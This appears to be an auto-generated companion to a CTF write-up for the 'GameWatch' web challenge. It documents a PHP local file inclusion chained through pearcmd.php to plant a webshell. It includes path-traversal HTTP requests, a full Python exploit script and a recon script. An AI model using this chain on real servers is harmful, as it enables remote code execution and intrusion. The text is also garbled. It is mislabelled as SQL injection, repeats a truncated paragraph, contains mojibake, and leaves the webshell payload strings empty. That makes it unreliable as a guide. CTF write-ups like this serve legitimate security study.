# writeups

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-AF72D1E74C6E3A03`
> Repository: umair-aziz025/CTF_WRITEUPS
> Original path: Ramadan CTF 2026/writeups/gamewatch_writeup.md
> Source: https://github.com/umair-aziz025/CTF_WRITEUPS/blob/6146a7dc24011d0b95b3d937eafbe2cd343c24d8/Ramadan%20CTF%202026/writeups/gamewatch_writeup.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: web_exploitation

**Category:** `web_exploitation`
**Subcategory:** `sql_injection`
**Platform:** Ramadan CTF 2026
**Difficulty:** 

## Description

﻿# GameWatch Challenge: GameWatch Category: Web Difficulty: Medium Points: 100 Flag: <REDACTED_FLAG>

## Concept

﻿# GameWatch Challenge: GameWatch Category: Web Difficulty: Medium Points: 100 Flag: <REDACTED_FLAG>

## Objective

Reproduce the documented solution for writeups and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- 2.2 Endpoint Fingerprinting
- 3.1 Identifying the LFI
- 3.3 Key phpinfo Findings
- 4.2 Confirming pearcmd.php Accessibility

## Tools

python, file, git, docker

## Phases

### analysis: 2.2 Endpoint Fingerprinting

Perform the documented 2.2 Endpoint Fingerprinting step.

Documented artifact:
/                    â†’ 29465 bytes  (main game listing)
/index.php           â†’ 29465 bytes  (same)
/search.php?q=       â†’ 128791 bytes (full game list in search)
/game.php?id=gta5    â†’ 10231 bytes  (single game detail)
/config/games.php    â†’ 0 bytes      (exists, returns empty)
/info.php            â†’ 72467 bytes  (full phpinfo page)

### analysis: 3.1 Identifying the LFI

The index.php page accepts a page GET parameter. Through error-based analysis, we determined the include pattern: When an invalid page is supplied, a PHP warning is emitted: This confirms path traversal is possible via ../ sequences, but .php is always appended.

```php
// Line 44 of /var/www/html/index.php
include('./pages/' . $_GET['page'] . '.php');
```

**Expected:** Warning: include(./pages/INVALID.php): failed to open stream

### analysis: 3.3 Key phpinfo Findings

From the phpinfo dump, we extracted critical configuration: register_argc_argv = On is the crucial setting â€” it allows pearcmd.php to receive arguments from the query string.

Documented artifact:
register_argc_argv = On          â† KEY for pearcmd.php exploitation
allow_url_include  = Off
allow_url_fopen    = On
include_path       = .:/app/gamewatch:/usr/local/lib/php
disable_functions  = (none critical)
DOCUMENT_ROOT      = /var/www/html

### analysis: 4.2 Confirming pearcmd.php Accessibility

Result: 2,692 bytes response with no include warning â†’ pearcmd.php is includable!

Documented artifact:
GET /index.php?page=../../../../usr/local/lib/php/pearcmd HTTP/1.1

### exploitation: 4.3 Exploitation Chain

Step 1: Write a webshell via pearcmd's config-create command The trick is to use raw HTTP (no URL encoding) to preserve tags in the payload. Using a raw socket ensures the , ?, = characters are not percent-encoded: The + characters serve as argument separators for pearcmd's ARGV parsing. This instructs pearcmd to: 1. Execute the config-create command 2. Use as the config template content 3. Write the output to /tmp/shell.php Note: The backtick webshell () was the only payload that bypassed Apach

Documented artifact:
GET /index.php?page=../../../../usr/local/lib/php/pearcmd&+config-create+/+/tmp/shell.php HTTP/1.1
Host: TARGET:PORT
Connection: close

**Expected:** output to /tmp/shell.

### exploitation: 4.3 Exploitation Chain (command 2)

Step 1: Write a webshell via pearcmd's config-create command The trick is to use raw HTTP (no URL encoding) to preserve tags in the payload. Using a raw socket ensures the , ?, = characters are not percent-encoded: The + characters serve as argument separators for pearcmd's ARGV parsing. This instructs pearcmd to: 1. Execute the config-create command 2. Use as the config template content 3. Write the output to /tmp/shell.php Note: The backtick webshell () was the only payload that bypassed Apach

Documented artifact:
GET /index.php?page=../../../../tmp/shell&1=cat+/flag* HTTP/1.1

**Expected:** output to /tmp/shell.

### exploitation: 4.3 Exploitation Chain (command 3)

Step 1: Write a webshell via pearcmd's config-create command The trick is to use raw HTTP (no URL encoding) to preserve tags in the payload. Using a raw socket ensures the , ?, = characters are not percent-encoded: The + characters serve as argument separators for pearcmd's ARGV parsing. This instructs pearcmd to: 1. Execute the config-create command 2. Use as the config template content 3. Write the output to /tmp/shell.php Note: The backtick webshell () was the only payload that bypassed Apach

Documented artifact:
<REDACTED_FLAG>

**Expected:** output to /tmp/shell.

### analysis: 6.1 Usage

Perform the documented 6.1 Usage step.

```bash
python pearcmd_raw_exploit.py
```

### exploitation: 6.2 Full Exploit Code

Perform the documented 6.2 Full Exploit Code step.

```python
#!/usr/bin/env python3
"""Exploit GameWatch via pearcmd.php LFI to RCE."""

import socket
import re
import sys
import random
import string
import requests
import time

BASE = "http://{target_ip}:33507"
HOST = "{target_ip}"
PORT = 33507

PEAR_INCLUDE = "../../../../usr/local/lib/php/pearcmd"

rand = ''.join(random.choices(string.ascii_lowercase, k=5))

def raw_http_get(path):
    """Send a raw HTTP GET request without any URL encoding."""
    sock = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
    sock.settimeout(15)
    sock.connect((HOST, PORT))
    
    request = (
        f"GET {path} HTTP/1.1\r\n"
        f"Host: {HOST}:{PORT}\r\n"
        f"Connection: close\r\n"
        f"User-Agent: Mozilla/5.0\r\n"
        f"\r\n"
    )
    sock.sendall(request.encode())
    
    response = b""
    while True:
        try:
            chunk = sock.recv(4096)
            if not chunk:
                break
            response += chunk
        except socket.timeout:
            break
    
    sock.close()
    
    parts = response.split(b"\r\n\r\n", 1)
    headers = parts[0].decode('utf-8', errors='ignore')
    body = parts[1].decode('utf-8', errors='ignore') if len(parts) > 1 else ""
    return headers, body

def lfi_include(page, extra_params=""):
    """Include a file via LFI."""
    url = f"{BASE}/index.php?page={page}"
    if extra_params:
        url += f"&{extra_params}"
    r = requests.get(url, timeout=15)
    return r.text

# === Step 1: Create webshell via pearcmd config-create ===
shell_path = f"/tmp/<REDACTED_FLAG>"
# Backtick shell - short enough to bypass input validation
payload = ""

print(f"[*] Target: {BASE}")
print(f"[*] Creating shell at {shell_path}.php")

# Raw HTTP to preserve , ? characters unencoded
# Format: ?page=PEAR_PATH&+config-create+/PAYLOAD+/OUTPUT.php
path = (
    f"/index.php?page={PEAR_INCLUDE}"
    f"&+config-create+/{payload}+{shell_path}.php"
)

headers, body = raw_http_get(path)
print(f"[*] config-create response: {len(body)} bytes")

# === Step 2: Include shell via LFI and read flag ===
time.sleep(0.5)
lfi_path = f"../../../../{shell_path.lstrip('/')}"

for cmd in ["cat /flag*", "cat /flag.txt", "cat /flag", "id"]:
    r = requests.get(
        f"{BASE}/index.php",
        params={"page": lfi_path, "1": cmd},
        timeout=15
    )
    
    flag_match = re.search(r'VBD\{[^}]+\}', r.text)
    if flag_match:
        print(f"\n[+] FLAG: {flag_match.group(0)}")
        sys.exit(0)
    
    if "uid=" in r.text or "root:" in r.text:
        # Extract command output from HTML
        clean = re.sub(r']+>', '\n', r.text)
        for line in clean.split('\n'):
            line = line.strip()
            if line and "gamewatch" not in line.lower():
                print(f"    > {line[:200]}")

print("[-] Flag not found - try manually")
```

### recon: 6.3 Recon Script (rapid_recon_gamewatch.py)

This script was used to discover that pearcmd.php was includable and register_argc_argv was On:

```python
#!/usr/bin/env python3
"""Rapid recon - key discovery: pearcmd.php includable + register_argc_argv=On."""

import requests
import re
import urllib.parse

BASE = "http://TARGET:PORT"
s = requests.Session()

def lfi(page):
    url = f"{BASE}/index.php?page={urllib.parse.quote(page, safe='')}"
    return s.get(url, timeout=15)

# Check pearcmd.php accessibility
pear_paths = [
    "../../../../usr/local/lib/php/pearcmd",
    "../../../usr/local/lib/php/pearcmd",
    "../../../../usr/share/php/pearcmd",
]

for path in pear_paths:
    r = lfi(path)
    has_warning = bool(re.search(r'include\(\./pages/', r.text))
    if not has_warning:
        print(f"[+] pearcmd accessible via: page={path} ({len(r.text)} bytes)")

# Check register_argc_argv from phpinfo
r = lfi("../info")
if "register_argc_argv" in r.text:
    m = re.search(r'register_argc_argv.*?]*>(On|Off)', r.text, re.DOTALL)
    if m:
        print(f"[+] register_argc_argv = {m.group(1)}")
```

## Source

- Repository: `umair-aziz025/CTF_WRITEUPS`
- Path: `Ramadan CTF 2026/writeups/gamewatch_writeup.md`
- Commit: `6146a7dc24011d0b95b3d937eafbe2cd343c24d8`
- URL: https://github.com/umair-aziz025/CTF_WRITEUPS/blob/6146a7dc24011d0b95b3d937eafbe2cd343c24d8/Ramadan%20CTF%202026/writeups/gamewatch_writeup.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
